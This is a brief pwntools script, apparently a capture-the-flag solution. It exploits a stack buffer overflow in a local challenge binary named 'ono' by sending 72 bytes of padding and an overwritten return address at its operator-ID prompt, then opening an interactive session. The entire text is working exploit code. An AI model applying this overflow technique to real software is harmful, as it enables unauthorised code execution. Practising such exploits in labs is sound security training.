from pwn import *

exe = context.binary = ELF("./ono", checksec=False)

p = process("./ono")
print(p.recvline())
print(p.recvline())

payload = b"A" * 72
payload += p64(0x401292)

p.sendlineafter(b"[ONO-SENDAI VII] Waiting for operator ID:", payload)
p.interactive()
